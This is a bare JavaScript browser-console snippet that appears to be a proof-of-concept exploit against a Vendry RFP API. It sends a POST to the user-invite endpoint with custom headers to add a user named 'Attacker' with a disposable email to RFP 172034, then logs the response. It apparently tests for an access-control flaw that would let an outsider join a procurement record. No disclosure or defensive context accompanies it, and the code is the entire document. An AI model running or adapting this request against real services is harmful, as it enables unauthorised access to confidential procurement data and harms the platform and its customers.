(async () => {
    try {
        const response = await fetch("/api/rfp/user/invite", {
            method: "POST",
            credentials: "same-origin",
            headers: {
                "Content-Type": "application/json",
                "Accept": "application/json",
                "X-Vendry-No-Blackbird": "1",
                "X-Vendry-Source": "WEB"
            },
            body: JSON.stringify({
                rfpId: 172034,
                firstName: "Attacker",
                lastName: "Peter",
                email: "gasih72663@mitsibishi.com"
            })
        });

        console.log("Status:", response.status);
        console.log("Response:", await response.text());

    } catch (error) {
        console.error("Request failed:", error);
    }
})();
